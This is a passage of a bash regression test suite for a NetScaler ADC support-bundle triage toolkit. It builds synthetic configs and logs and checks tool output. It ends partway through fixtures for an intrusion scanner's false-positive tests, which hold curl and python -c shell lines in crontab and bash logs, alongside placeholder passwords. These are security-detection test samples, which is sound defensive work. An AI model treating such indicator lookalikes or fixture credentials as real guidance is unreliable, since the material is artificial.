    # Assert 53: mpstelem on ADC reads admparam.conf + var/mastools/logs/ proxy 407
    out_mt14=$(bash +m -i -c "_NS_QUIET_LOAD=1 source '$TARGET_LOADER' >/dev/null 2>&1; cd '$NS14_ADC' && mpstelem" </dev/null 2>&1)
    if echo "$out_mt14" | grep -q "adm_ip=10.74.1.40" && echo "$out_mt14" | grep -q "HTTP 407 Proxy Authentication Required"; then
        echo "[PASS] [V33-MASTOOLS-LOG] mpstelem parsed admparam.conf & var/mastools/logs/ proxy 407 error."
        PASS=$((PASS + 1))
    else
        echo "[FAIL] [V33-MASTOOLS-LOG] mpstelem missed admparam.conf or var/mastools/logs/!"
        FAIL=$((FAIL + 1))
    fi

    # Assert 54: nsnotice surfaces nsumond.log & nsgw surfaces vpndebug.log + portaltheme.log
    out_not14=$(bash +m -i -c "_NS_QUIET_LOAD=1 source '$TARGET_LOADER' >/dev/null 2>&1; cd '$NS14_ADC' && nsnotice" </dev/null 2>&1)
    out_gw14=$(bash +m -i -c "_NS_QUIET_LOAD=1 source '$TARGET_LOADER' >/dev/null 2>&1; cd '$NS14_ADC' && nsgw" </dev/null 2>&1)
    if echo "$out_not14" | grep -q "nssf.pl probe failed" && echo "$out_gw14" | grep -q "STA ticket error invalid response" && echo "$out_gw14" | grep -q "RfWebUI_Corp"; then
        echo "[PASS] [V33-UMON-VPNDBG] nsnotice surfaced nsumond.log & nsgw surfaced vpndebug.log + portaltheme.log."
        PASS=$((PASS + 1))
    else
        echo "[FAIL] [V33-UMON-VPNDBG] nsnotice or nsgw missed nsumond/vpndebug/portaltheme!"
        FAIL=$((FAIL + 1))
    fi

    # Assert 55: nstriage flags signedexe.log, nsumond.log & showcmds.txt GSLB MEP DOWN (real bundle sources only!)
    out_tri14=$(bash +m -i -c "_NS_QUIET_LOAD=1 source '$TARGET_LOADER' >/dev/null 2>&1; cd '$NS14_ADC' && nstriage -q" </dev/null 2>&1)
    if echo "$out_tri14" | grep -q "Signed-executable integrity violation" && echo "$out_tri14" | grep -q "GSLB remote site / MEP marked DOWN" && echo "$out_tri14" | grep -q "Custom monitor (nsumond) errors"; then
        echo "[PASS] [V33-TRIAGE-BUNDLE] nstriage flagged signedexe, nsumond & showcmds GSLB MEP DOWN cleanly."
        PASS=$((PASS + 1))
    else
        echo "[FAIL] [V33-TRIAGE-BUNDLE] nstriage missed real-bundle v3.3 silent-killer checks!"
        FAIL=$((FAIL + 1))
    fi

    # Assert 56: lcsh includes verified 14.1 live-only tools (check vpn vserver, /tmp/nskrb.debug, drill, Cloud VPX, FIPS warning) & nslic reads report.xml
    out_lcsh=$(bash +m -i -c "_NS_QUIET_LOAD=1 source '$TARGET_LOADER' >/dev/null 2>&1; lcsh" </dev/null 2>&1)
    out_lic14=$(bash +m -i -c "_NS_QUIET_LOAD=1 source '$TARGET_LOADER' >/dev/null 2>&1; cd '$NS14_ADC' && nslic" </dev/null 2>&1)
    if echo "$out_lcsh" | grep -q "check vpn vserver" && echo "$out_lcsh" | grep -q "/tmp/nskrb.debug" && echo "$out_lcsh" | grep -q "drill <fqdn>" && echo "$out_lcsh" | grep -q "CTX209146" && echo "$out_lcsh" | grep -q "Cloud VPX" && echo "$out_lic14" | grep -q "ACTIVE"; then
        echo "[PASS] [V33-LCSH-LIC] lcsh has verified 14.1 live-only CLI/pipes/drill/Cloud-VPX/FIPS safety & nslic reads xml/report.xml."
        PASS=$((PASS + 1))
    else
        echo "[FAIL] [V33-LCSH-LIC] lcsh or nslic missing v3.3 updates!"
        FAIL=$((FAIL + 1))
    fi


    # ========================================================================
    # PHASE 13: v3.4 MULTI-CONFIG COMPARISON (-a / -A / -c) & LCSH TOPICS
    # ========================================================================
    echo -e "\n=== [PHASE 13: v3.4 MULTI-CONFIG (-a/-A/-c) & LCSH PORTS/QOL SUITE] ==="
    MC_CASE="$TMP_BASE/101980144"
    MC_ADC="$MC_CASE/collector_P_10.80.1.10_27Dec2026_12_00"
    mkdir -p "$MC_ADC/nsconfig/partitions/TenantA" "$MC_ADC/shell"

    cat << 'EOF' > "$MC_ADC/nsconfig/ns.conf"
#NS14.1 Build 73.49
#Last modified by `save config`, Sun Dec 27 12:00:00 2026
set ns config -IPAddress 10.80.1.10 -netmask 255.255.255.0
add ns ip 10.80.1.11 255.255.255.0 -type SNIP
add server srv_bill 10.80.2.20
add service svc_bill srv_bill HTTP 8080
add lb vserver vs_billing SSL 10.80.1.50 443
bind lb vserver vs_billing svc_bill
add ssl certKey ck_prod_2026 -cert prod2026.crt -key prod2026.key
add ssl certKey ck_inter -cert inter.crt
link ssl certKey ck_prod_2026 ck_inter
bind ssl vserver vs_billing -certkeyName ck_prod_2026
add gslb site Site_US 10.80.1.10
add gslb site Site_EU 10.81.1.10
add vpn vserver gw_corp SSL 203.0.113.80 443
bind vpn vserver gw_corp -staServer "https://ddc-new.corp.local"
EOF

    cp "$MC_ADC/nsconfig/ns.conf" "$MC_ADC/nsconfig/ns.conf.0"

    cat << 'EOF' > "$MC_ADC/nsconfig/ns.conf.NS13.1-53.24"
#NS13.1 Build 53.24
#Last modified by `save config`, Fri Dec 20 09:00:00 2026
set ns config -IPAddress 10.80.1.10 -netmask 255.255.255.0
add server srv_bill 10.80.2.10
add service svc_bill srv_bill HTTP 80
add lb vserver vs_billing SSL 10.80.1.50 443
bind lb vserver vs_billing svc_bill
add ssl certKey ck_prod_2025 -cert prod2025.crt -key prod2025.key
bind ssl vserver vs_billing -certkeyName ck_prod_2025
add filter policy fp_old ns_true RESET
add gslb site Site_US 10.80.1.10
add vpn vserver gw_corp SSL 203.0.113.80 443
bind vpn vserver gw_corp -staServer "https://ddc-old.corp.local"
EOF

    cat << 'EOF' > "$MC_ADC/nsconfig/partitions/TenantA/ns.conf"
#NS14.1 Build 73.49
add server srv_ten 10.90.1.10
add service svc_ten srv_ten HTTP 80
add lb vserver vs_tenant SSL 10.90.1.50 443
bind lb vserver vs_tenant svc_ten
EOF

    # Assert 57: nsips -a vs_billing
    out_mc_ips=$(bash +m -i -c "_NS_QUIET_LOAD=1 source '$TARGET_LOADER' >/dev/null 2>&1; cd '$MC_ADC' && nsips -a vs_billing" </dev/null 2>&1)
    if echo "$out_mc_ips" | grep -q "10.80.2.20:8080" && echo "$out_mc_ips" | grep -q "10.80.2.10:80" && echo "$out_mc_ips" | grep -q "IDENTICAL to nsconfig/ns.conf" && echo "$out_mc_ips" | grep -q "DIFFERS from nsconfig/ns.conf" && echo "$out_mc_ips" | grep -q "PART:TenantA"; then
        echo "[PASS] [V34-MC-NSIPS] nsips -a compared Saved vs .0 (collapsed), pre-upgrade NS13.1 (differs) & TenantA partition."
        PASS=$((PASS + 1))
    else
        echo "[FAIL] [V34-MC-NSIPS] nsips -a multi-config comparison failed!"
        FAIL=$((FAIL + 1))
    fi

    # Assert 58: nslist -a vs_billing + nslist -c <file>
    out_mc_list=$(bash +m -i -c "_NS_QUIET_LOAD=1 source '$TARGET_LOADER' >/dev/null 2>&1; cd '$MC_ADC' && nslist -a vs_billing" </dev/null 2>&1)
    out_mc_lc=$(bash +m -i -c "_NS_QUIET_LOAD=1 source '$TARGET_LOADER' >/dev/null 2>&1; cd '$MC_ADC' && nslist -c '$MC_ADC/nsconfig/ns.conf.NS13.1-53.24' vs_billing" </dev/null 2>&1)
    if echo "$out_mc_list" | grep -q "ck_prod_2026" && echo "$out_mc_list" | grep -q "ck_prod_2025" && echo "$out_mc_lc" | grep -q "ck_prod_2025" && ! echo "$out_mc_lc" | grep -q "ck_prod_2026"; then
        echo "[PASS] [V34-MC-NSLIST] nslist -a and nslist -c cleanly compared SSL/member bindings across configs."
        PASS=$((PASS + 1))
    else
        echo "[FAIL] [V34-MC-NSLIST] nslist -a or nslist -c missed config differences!"
        FAIL=$((FAIL + 1))
    fi

    # Assert 59: nscerts -a and nscerts -A
    out_mc_certs=$(bash +m -i -c "_NS_QUIET_LOAD=1 source '$TARGET_LOADER' >/dev/null 2>&1; cd '$MC_ADC' && nscerts -a" </dev/null 2>&1)
    out_mc_certsA=$(bash +m -i -c "_NS_QUIET_LOAD=1 source '$TARGET_LOADER' >/dev/null 2>&1; cd '$MC_ADC' && nscerts -A" </dev/null 2>&1)
    if echo "$out_mc_certs" | grep -q "prod2026.crt" && echo "$out_mc_certs" | grep -q "prod2025.crt" && echo "$out_mc_certs" | grep -q "ck_prod_2026 -> ck_inter" && echo "$out_mc_certsA" | grep -q "printed because -A was used"; then
        echo "[PASS] [V34-MC-NSCERTS] nscerts -a showed certKey/chain/binding evolution & -A printed full uncollapsed output."
        PASS=$((PASS + 1))
    else
        echo "[FAIL] [V34-MC-NSCERTS] nscerts -a or -A failed!"
        FAIL=$((FAIL + 1))
    fi

    # Assert 60: nsgslb -a, nsaudit -a --upgrade & nsgw -a
    out_mc_gslb=$(bash +m -i -c "_NS_QUIET_LOAD=1 source '$TARGET_LOADER' >/dev/null 2>&1; cd '$MC_ADC' && nsgslb -a" </dev/null 2>&1)
    out_mc_aud=$(bash +m -i -c "_NS_QUIET_LOAD=1 source '$TARGET_LOADER' >/dev/null 2>&1; cd '$MC_ADC' && nsaudit -a --upgrade" </dev/null 2>&1)
    out_mc_gw=$(bash +m -i -c "_NS_QUIET_LOAD=1 source '$TARGET_LOADER' >/dev/null 2>&1; cd '$MC_ADC' && nsgw -a" </dev/null 2>&1)
    if echo "$out_mc_gslb" | grep -q "Site_EU" && echo "$out_mc_gslb" | grep -q "DIFFERS from" && echo "$out_mc_aud" | grep -q "classic policy" && echo "$out_mc_gw" | grep -q "ddc-new.corp.local" && echo "$out_mc_gw" | grep -q "ddc-old.corp.local"; then
        echo "[PASS] [V34-MC-GSLB-AUD-GW] nsgslb -a, nsaudit -a --upgrade & nsgw -a caught all historical config differences."
        PASS=$((PASS + 1))
    else
        echo "[FAIL] [V34-MC-GSLB-AUD-GW] nsgslb -a, nsaudit -a, or nsgw -a failed!"
        FAIL=$((FAIL + 1))
    fi

    # Assert 61: lcsh ports & lcsh qol + zero leaked helpers
    out_lp=$(bash +m -i -c "_NS_QUIET_LOAD=1 source '$TARGET_LOADER' >/dev/null 2>&1; lcsh ports" </dev/null 2>&1)
    out_lq=$(bash +m -i -c "_NS_QUIET_LOAD=1 source '$TARGET_LOADER' >/dev/null 2>&1; lcsh qol" </dev/null 2>&1)
    lc_leak=$(bash +m -i -c "_NS_QUIET_LOAD=1 source '$TARGET_LOADER' >/dev/null 2>&1; lcsh ports >/dev/null; type _lcsh_ports >/dev/null 2>&1 && echo _lcsh_ports" </dev/null 2>/dev/null)
    if echo "$out_lp" | grep -q "UDP 3003" && echo "$out_lp" | grep -q "telnet://<IP>:<PORT>" && echo "$out_lp" | grep -q "nstcpdump.sh" && echo "$out_lp" | grep -q "show ns acl" && echo "$out_lq" | grep -q "show ns runningConfig" && echo "$out_lq" | grep -q "drill <fqdn>" && [ -z "$lc_leak" ]; then
        echo "[PASS] [V34-LCSH-TOPICS] lcsh ports & lcsh qol verified (port matrix, curl telnet://, nstcpdump.sh, ACLs, QoL, zero leaks)."
        PASS=$((PASS + 1))
    else
        echo "[FAIL] [V34-LCSH-TOPICS] lcsh ports/qol missing expected content or leaked helper ($lc_leak)!"
        FAIL=$((FAIL + 1))
    fi


    # Assert 62: sysinfo FIPS/HSM detection (positive HW HSM + SW FIPS + ZERO false positives on real non-FIPS VPX-on-SDX) + nslic show ns laslicense
    FIPS_HW="$TMP_BASE/101980145/collector_P_10.81.1.10_28Dec2026_12_00"
    FIPS_SW="$TMP_BASE/101980145/collector_P_10.81.1.20_28Dec2026_12_00"
    NON_FIPS="$TMP_BASE/101980145/collector_P_10.81.1.30_28Dec2026_12_00"
    mkdir -p "$FIPS_HW"/{nsconfig,shell} "$FIPS_SW"/{nsconfig,shell} "$NON_FIPS"/{nsconfig,shell,var/nslog}

    echo "#NS14.1 Build 66.62" > "$FIPS_HW/nsconfig/ns.conf"
    cat << 'EOF' > "$FIPS_HW/shell/showcmds.txt"
exec: show ssl fips
        FIPS HSM Info:
        HSM Label : ProdHSM01
        Initialization : FIPS-140-2 Level 2
        HSM Model : NITROX-III
 Done
EOF
    echo "#NS14.1 Build 43.142.fips.nc" > "$FIPS_SW/nsconfig/ns.conf"
    cat << 'EOF' > "$FIPS_SW/shell/showcmds.txt"
exec: show system fipsStatus
        FipsStatus: System is operating in FIPS mode
 Done
EOF
    echo "#NS14.1 Build 73.49" > "$NON_FIPS/nsconfig/ns.conf"
    echo "qat0: Found Intel QAT model C62xvf crypto device: 8086:37c9" > "$NON_FIPS/var/nslog/dmesg.boot"
    cat << 'EOF' > "$NON_FIPS/shell/showcmds.txt"
exec: show ssl cipher
34)     Alias Name: FIPS
        Description: FIPS Approved Ciphers
 Done
exec: show ssl fips
ERROR: Operation not permitted - Either FIPS card not present or not initialized, check SVM/Dom0.
exec: show ssl fipsKey
ERROR: Operation not permitted - no FIPS card present in the system
exec: show ssl hsmKey
 Done
exec: show ssl service
        Non FIPS Ciphers: DISABLED
 Done
exec: show ns license
        Load Balancing: YES
 Done
exec: show ns laslicense
        Status:  INACTIVE        DaysToExpiration:  0
 Done
EOF

    out_fhw=$(bash +m -i -c "_NS_QUIET_LOAD=1 source '$TARGET_LOADER' >/dev/null 2>&1; cd '$FIPS_HW' && sysinfo" </dev/null 2>&1)
    out_fsw=$(bash +m -i -c "_NS_QUIET_LOAD=1 source '$TARGET_LOADER' >/dev/null 2>&1; cd '$FIPS_SW' && sysinfo" </dev/null 2>&1)
    out_fnf=$(bash +m -i -c "_NS_QUIET_LOAD=1 source '$TARGET_LOADER' >/dev/null 2>&1; cd '$NON_FIPS' && sysinfo" </dev/null 2>&1)
    out_nlas=$(bash +m -i -c "_NS_QUIET_LOAD=1 source '$TARGET_LOADER' >/dev/null 2>&1; cd '$NON_FIPS' && nslic" </dev/null 2>&1)
    if echo "$out_fhw" | grep -q "YES -- Hardware HSM (NITROX-III) \[Label: ProdHSM01\]" && echo "$out_fhw" | grep -q "CTX209146" && echo "$out_fsw" | grep -q "Software/Platform FIPS Mode ACTIVE" && echo "$out_fnf" | grep -q "\[FIPS / HSM\] : No (Standard non-FIPS appliance)" && echo "$out_nlas" | grep -q "show ns laslicense" && echo "$out_nlas" | grep -q "Status:  INACTIVE"; then
        echo "[PASS] [V34-FIPS-AND-LAS] sysinfo caught HW HSM & SW FIPS, had zero false positives on real VPX-on-SDX & nslic read show ns laslicense."
        PASS=$((PASS + 1))
    else
        echo "[FAIL] [V34-FIPS-AND-LAS] FIPS detection or show ns laslicense failed!"
        FAIL=$((FAIL + 1))
    fi


    # ========================================================================
    # PHASE 14: v3.5 ALLOWLIST GATE, BUGS/FPS, 3-TIER TLS, PARITY & QOL SUITE
    # ========================================================================
    echo -e "\n=== [PHASE 14: v3.5 ALLOWLIST GATE, BUGS/FPS, 3-TIER TLS, PARITY & QOL] ==="

    TK_ISO="$TMP_BASE/tk_iso"
    mkdir -p "$TK_ISO"
    cp "$TARGET_DIR/load_toolkit.sh" "$TARGET_DIR"/[0-9][0-9]_*.sh "$TK_ISO/"

    # Assert 63: Default-Restricted Allowlist Gate + mid-session rm + open/close + 100 KB rotation
    out_den1=$(bash +m -i -c "_NS_TEST_SIMULATE_USER=randguy _NS_QUIET_LOAD=1 source '$TK_ISO/load_toolkit.sh'; type sysinfo >/dev/null 2>&1 && echo LEAKED" </dev/null 2>&1)
    bash +m -i -c "_NS_QUIET_LOAD=1 source '$TK_ISO/load_toolkit.sh' >/dev/null 2>&1; nsaccess allow friend1 24h" </dev/null >/dev/null 2>&1
    out_all1=$(bash +m -i -c "_NS_TEST_SIMULATE_USER=friend1 _NS_QUIET_LOAD=1 source '$TK_ISO/load_toolkit.sh' >/dev/null 2>&1; cd '$ADC_DIR' && sysinfo" </dev/null 2>&1)
    out_rev1=$(bash +m -i -c "_NS_TEST_SIMULATE_USER=friend1 _NS_QUIET_LOAD=1 source '$TK_ISO/load_toolkit.sh' >/dev/null 2>&1; cd '$ADC_DIR' && nsctx >/dev/null 2>&1; rm -f '$TK_ISO/.access_allow'; sysinfo; nsmatch" </dev/null 2>&1)
    bash +m -i -c "_NS_QUIET_LOAD=1 source '$TK_ISO/load_toolkit.sh' >/dev/null 2>&1; nsaccess open 2" </dev/null >/dev/null 2>&1
    out_open1=$(bash +m -i -c "_NS_TEST_SIMULATE_USER=guest99 _NS_QUIET_LOAD=1 source '$TK_ISO/load_toolkit.sh' >/dev/null 2>&1; echo GUEST_OK" </dev/null 2>&1)
    bash +m -i -c "_NS_QUIET_LOAD=1 source '$TK_ISO/load_toolkit.sh' >/dev/null 2>&1; nsaccess close" </dev/null >/dev/null 2>&1
    out_cls1=$(bash +m -i -c "_NS_TEST_SIMULATE_USER=guest99 _NS_QUIET_LOAD=1 source '$TK_ISO/load_toolkit.sh'" </dev/null 2>&1)
    dd if=/dev/zero bs=1024 count=105 2>/dev/null | tr '\0' 'A' > "$TK_ISO/.usage_logs/rotuser.log"
    bash +m -i -c "_NS_QUIET_LOAD=1 source '$TK_ISO/load_toolkit.sh' >/dev/null 2>&1; nsaccess allow rotuser perm" </dev/null >/dev/null 2>&1
    bash +m -i -c "_NS_TEST_SIMULATE_USER=rotuser _NS_QUIET_LOAD=1 source '$TK_ISO/load_toolkit.sh' >/dev/null 2>&1" </dev/null >/dev/null 2>&1
    if echo "$out_den1" | grep -q "ACCESS DENIED" && ! echo "$out_den1" | grep -q "LEAKED" && echo "$out_all1" | grep -q "NSMPX-8900" && [ "$(echo "$out_rev1" | grep -c "ACCESS DENIED")" -ge 2 ] && echo "$out_open1" | grep -q "GUEST_OK" && echo "$out_cls1" | grep -q "ACCESS DENIED" && [ -f "$TK_ISO/.usage_logs/rotuser.log.1" ]; then
        echo "[PASS] [V35-NSACCESS-GATE-ROT] Default-restricted gate blocked random user, allowed friend1, blocked mid-session revoke, handled open/close & rotated >100KB log."
        PASS=$((PASS + 1))
    else
        echo "[FAIL] [V35-NSACCESS-GATE-ROT] nsaccess gate or 100KB log rotation failed!"
        FAIL=$((FAIL + 1))
    fi

    # Assert 64: BUG-01/02/03/04/05/06/08/09/11 + FP-01/02/03/04/05/06 + CS default LB & nFactor dead-end
    V35_CASE="$TMP_BASE/101980200"
    V35_ADC1="$V35_CASE/collector_P_10.85.1.10_01Dec2026_12_00"
    V35_ADC2="$V35_CASE/collector_S_10.85.1.20_01Dec2026_12_00"
    mkdir -p "$V35_ADC1"/{nsconfig/ssl,nsconfig/license,shell,var/log,offline_analysis} "$V35_ADC2"/{nsconfig,shell,var/log}
    jwt_hdr=$(printf '{"alg":"RS256"}' | openssl base64 -A | tr '+/' '-_' | tr -d '=')
    jwt_pay=$(printf '{"sub":"las","exp":1893456000}' | openssl base64 -A | tr '+/' '-_' | tr -d '=')
    printf '%s.%s.sig\n' "$jwt_hdr" "$jwt_pay" > "$V35_ADC1/nsconfig/license/adm_jwt"
    cat << 'EOF' > "$V35_ADC1/nsconfig/ns.conf"
#NS14.1 Build 73.49
set ns config -IPAddress 10.85.1.10 -netmask 255.255.255.0
add cluster instance 1
add ns ip 10.85.1.11 255.255.255.0 -type SNIP -gui ENABLED -mgmtAccess DISABLED
add ns ip6 2001:db8:85::11/64 -type SNIP
set ns rpcNode 10.85.1.10 -password secretpw -secure YES
add ssl certKey ck_exp_bound -cert exp_b.crt -key exp_b.key
add ssl certKey ck_exp_unused -cert exp_u.crt -key exp_u.key
add ssl profile prof_modern -tls13 ENABLED -tls12 ENABLED -tls11 DISABLED -tls1 DISABLED
add ssl profile prof_weak -tls1 ENABLED
add lb vserver vs_modern SSL 10.85.1.50 443
set ssl vserver vs_modern -sslProfile prof_modern
bind ssl vserver vs_modern -certkeyName ck_exp_bound
add lb vserver vs_legacy SSL 10.85.1.51 443
bind ssl vserver vs_legacy -certkeyName ck_exp_bound
add cs vserver cs_broken SSL 10.85.1.60 443
bind cs vserver cs_broken -lbvserver lb_does_not_exist
bind ssl vserver cs_broken -certkeyName ck_exp_bound
add vpn vserver gw_mod SSL 10.85.1.70 443
bind vpn vserver gw_mod -policy sp_mod -priority 100
bind vpn vserver gw_mod -staServer "https://ddc1.corp.local"
bind ssl vserver gw_mod -certkeyName ck_exp_bound
add vpn sessionAction sa_mod -transparentInterception OFF -SSO ON
add vpn sessionPolicy sp_mod "HTTP.REQ.HEADER(\"User-Agent\").CONTAINS(\"Citrix\")" sa_mod
add authentication policylabel pl_empty -loginSchema LSCHEMA_INT
bind authentication vserver aaa_vs -policy auth_p1 -priority 100 -nextFactor pl_empty
EOF
    cat << 'EOF' > "$V35_ADC1/shell/showcmds.txt"
exec: show ssl certKey
1) Name: ck_exp_bound
   Status: Expired, Days to expiration: -5
2) Name: ck_exp_unused
   Status: Expired, Days to expiration: -30
 Done
exec: show vpn vserver
1) gw_mod (10.85.1.70:443) - SSL
   Sta Server: https://ddc1.corp.local (State: DOWN)
 Done
EOF
    echo '198.51.100.20 - - [01/Dec/2026:12:00:02 +0000] "GET /Citrix/StoreWeb HTTP/1.1" 401 0' > "$V35_ADC1/var/log/httpaccess-vpn.log"
    echo "OLD_VPNDEBUG_LINE" > "$V35_ADC1/var/log/vpndebug.log.0"
    echo "NEW_VPNDEBUG_STA_TIMEOUT" > "$V35_ADC1/var/log/vpndebug.log"
    echo "surgeq_tot_Wait 42" > "$V35_ADC1/offline_analysis/stats_newnslog"
    echo "Tue Dec  1 12:00:00 UTC 2026" > "$V35_ADC1/shell/date.out"

    # Node 2 has drifted config + RPC -secure NO mismatch + missing showcmds.txt (tests PARTIAL coverage!)
    sed 's/10.85.1.10/10.85.1.20/g; s/-secure YES/-secure NO/' "$V35_ADC1/nsconfig/ns.conf" > "$V35_ADC2/nsconfig/ns.conf"
    echo "add server srv_extra_drift 10.85.9.9" >> "$V35_ADC2/nsconfig/ns.conf"

    out_t35=$(bash +m -i -c "_NS_QUIET_LOAD=1 source '$TK_ISO/load_toolkit.sh' >/dev/null 2>&1; cd '$V35_ADC1' && nstriage -q" </dev/null 2>&1)
    out_a35=$(bash +m -i -c "_NS_QUIET_LOAD=1 source '$TK_ISO/load_toolkit.sh' >/dev/null 2>&1; cd '$V35_ADC1' && nsaudit" </dev/null 2>&1)
    out_s35=$(bash +m -i -c "_NS_QUIET_LOAD=1 source '$TK_ISO/load_toolkit.sh' >/dev/null 2>&1; cd '$V35_ADC1' && nssec" </dev/null 2>&1)
    out_g35=$(bash +m -i -c "_NS_QUIET_LOAD=1 source '$TK_ISO/load_toolkit.sh' >/dev/null 2>&1; cd '$V35_ADC1' && nsgw" </dev/null 2>&1)
    if echo "$out_t35" | grep -q "\[CRITICAL\].*Bound expired SSL certificate" && echo "$out_t35" | grep -q "1 Gateway STA Server(s) marked DOWN" && ! echo "$out_a35" | grep -q "missing key:" && echo "$out_a35" | grep -q "Classic Policies : Clean" && echo "$out_a35" | grep -q "default LB.*lb_does_not_exist" && echo "$out_a35" | grep -q "pl_empty" && ! echo "$out_s35" | grep -q "10.85.1.11" && echo "$out_g35" | grep -q "SessionPol: sp_mod -> sa_mod" && echo "$out_g35" | grep -q "HTTP 5xx: 0 | HTTP 401/403 (incl. normal NTLM/Auth): 1" && echo "$out_g35" | grep -q "NEW_VPNDEBUG_STA_TIMEOUT" && echo "$out_g35" | grep -q "ipv6.addr == 2001:db8:85::11"; then
        echo "[PASS] [V35-BUGS-FPS] Fixed BUG-02 bound-expired ANSI bug, FP-01..06, bind-before-add SessionPol, newest vpndebug, IPv6 SNIP & CS/nFactor checks."
        PASS=$((PASS + 1))
    else
        echo "[FAIL] [V35-BUGS-FPS] One or more BUG/FP fixes failed!"
        FAIL=$((FAIL + 1))
    fi

    # Assert 65: 3-Tier TLS Matrix (nstls), LAS JWT exp decode, nsperf, stateful nsredact & nsunpack traversal block
    out_tls=$(bash +m -i -c "_NS_QUIET_LOAD=1 source '$TK_ISO/load_toolkit.sh' >/dev/null 2>&1; cd '$V35_ADC1' && nstls" </dev/null 2>&1)
    out_lic=$(bash +m -i -c "_NS_QUIET_LOAD=1 source '$TK_ISO/load_toolkit.sh' >/dev/null 2>&1; cd '$V35_ADC1' && nslic" </dev/null 2>&1)
    out_prf=$(bash +m -i -c "_NS_QUIET_LOAD=1 source '$TK_ISO/load_toolkit.sh' >/dev/null 2>&1; cd '$V35_ADC1' && nsperf" </dev/null 2>&1)
    red_f="$TMP_BASE/redacted_ns.conf"
    bash +m -i -c "_NS_QUIET_LOAD=1 source '$TK_ISO/load_toolkit.sh' >/dev/null 2>&1; nsredact '$V35_ADC1/nsconfig/ns.conf' '$red_f'" </dev/null >/dev/null 2>&1
    if echo "$out_tls" | grep -E "vs_modern.*TLS1\.2,TLS1\.3" >/dev/null && echo "$out_tls" | grep -E "vs_legacy.*TLS1\.0,TLS1\.1,TLS1\.2 \[WEAK\]" >/dev/null && echo "$out_lic" | grep -q "2030-01-01" && echo "$out_prf" | grep -q "surgeq_tot_Wait" && grep -q "<REDACTED>" "$red_f" && grep -q "<IP_1>" "$red_f" && ! grep -q "secretpw" "$red_f"; then
        echo "[PASS] [V35-TLS-JWT-QOL] 3-tier nstls resolved profile vs legacy weak TLS, nslic decoded JWT exp (2030-01-01), nsperf & stateful nsredact verified."
        PASS=$((PASS + 1))
    else
        echo "[FAIL] [V35-TLS-JWT-QOL] nstls, JWT exp, nsperf, or nsredact failed!"
        FAIL=$((FAIL + 1))
    fi

    # Assert 66: Multi-bundle nsdeep -a -q generates 00_CASE_SUMMARY.txt + universal FILE PURPOSE headers + PARTIAL coverage on Node 2 + HA Config Parity DRIFTED + RPC -secure mismatch + nsclean dry-run/force
    bash +m -i -c "_NS_QUIET_LOAD=1 source '$TK_ISO/load_toolkit.sh' >/dev/null 2>&1; cd '$V35_CASE' && nsdeep -a -q" </dev/null >/dev/null 2>&1
    csum_f="$V35_CASE/101980200_triage/101980200_00_CASE_SUMMARY.txt"
    m00_f="$V35_CASE/101980200_triage/101980200_00_cross_bundle_match.txt"
    s01_f=$(find "$V35_CASE/101980200_triage" -name "*S-10.85.1.20*01_nstriage_report.txt" 2>/dev/null | head -n 1)
    fresh_tmp="/tmp/ns_fresh_guard_$$"
    touch "$fresh_tmp" "$TK_ISO/stale_leftover.bak"
    sleep 1
    out_cln_dry=$(bash +m -i -c "_NS_QUIET_LOAD=1 source '$TK_ISO/load_toolkit.sh' >/dev/null 2>&1; nsclean" </dev/null 2>&1)
    bash +m -i -c "_NS_QUIET_LOAD=1 source '$TK_ISO/load_toolkit.sh' >/dev/null 2>&1; nsclean -f" </dev/null >/dev/null 2>&1
    fresh_kept=0; [ -f "$fresh_tmp" ] && fresh_kept=1
    rm -f "$fresh_tmp"
    if [ -s "$csum_f" ] && grep -q "FILE PURPOSE : 00 ONE-PAGE EXECUTIVE CASE SUMMARY" "$csum_f" && grep -q "PARTIAL (missing: showcmds.txt)" "$s01_f" && grep -q "\[HA Config Parity\] DRIFTED" "$m00_f" && grep -q "RPC Node -secure mismatch" "$m00_f" && echo "$out_cln_dry" | grep -q "WOULD REMOVE.*stale_leftover.bak" && [ ! -f "$TK_ISO/stale_leftover.bak" ] && [ "$fresh_kept" -eq 1 ]; then
        echo "[PASS] [V35-CASESUM-PARITY-CLEAN] 00_CASE_SUMMARY.txt, universal headers, PARTIAL coverage, HA config/RPC parity & nsclean dry-run/force verified."
        PASS=$((PASS + 1))
    else
        echo "[FAIL] [V35-CASESUM-PARITY-CLEAN] 00_CASE_SUMMARY.txt, PARTIAL coverage, HA parity, or nsclean failed!"
        FAIL=$((FAIL + 1))
    fi


    # Assert 67: nssec production false-positive regression (stock /etc/crontab localhost curl, Console NS_PYSTACK_OK/hello NS Console python -c,
    #            diagnostic curl -iv, HTTP 200 401/403 byte-size collision & CONSOLE_CLOUD_AGENT NITRO 401, FreeBSD system-user comma list,
    #            while STILL catching real cron/bash/httpaccess IOCs!)
    NSSEC_CLEAN="$TMP_BASE/101980205/collector_P_10.248.65.32_20Oct2026_18_42"
    mkdir -p "$NSSEC_CLEAN"/{nsconfig,etc,shell,var/log,var/nslog}
    cat << 'EOF' > "$NSSEC_CLEAN/nsconfig/ns.conf"
#NS14.1 Build 73.49
set ns config -IPAddress 10.248.65.32 -netmask 255.255.255.0
add system user poc-acme -password secret -encrypted
add system user pps-admin -password secret -encrypted
bind system user pps-admin superuser 0
EOF
    cat << 'EOF' > "$NSSEC_CLEAN/etc/crontab"
# Stock FreeBSD/NetScaler crontab
*/30    *       *       *       *       root    curl http://localhost -o /dev/null 2>&1 > /dev/null
EOF
    cat << 'EOF' > "$NSSEC_CLEAN/var/log/bash.log.1"
Oct 20 16:12:07 <local7.notice> aus-ns-nsx02-prod bash[33794]: root on /dev/pts/0 shell_command="output=$(/var/python/bin/python -c "import sys; sys.stdout.write('hello NS Console\n')" 2>&1); [ $? -eq 0 ] && echo NS_PYSTACK_OK || echo "$output""
Oct 20 16:12:07 <local7.notice> aus-ns-nsx02-prod bash[33794]: root on /dev/pts/0 shell_command="output=$(/var/python/bin/python -c "import sys; sys.stdout.write('hello NS Console\n')" 2>&1)"
Dec  2 19:54:30 <local7.notice> ns bash[18290]: root on /dev/pts/0 shell_command="curl -iv http://10.199.201.21:8009/ -H "Host: storecrp1.gcigar.com""
Dec  2 19:55:00 <local7.notice> ns bash[18290]: root on /dev/pts/0 shell_command="rsync -av /nsconfig/ns.conf /var/tmp_bkp"
EOF
    cat << 'EOF' > "$NSSEC_CLEAN/var/log/httpaccess.log.0"
10.143.96.42 -> 10.248.65.32 - - [20/Oct/2026:16:37:28 +0000] [32751] "GET /nitro/v1/config/sslcertkey_binding/wildcard_pps.io?format=json&sessionid=[FILTERED] HTTP/1.1" 200 403 "-" "CONSOLE_CLOUD_AGENT" "Time: 9068 microsecs"
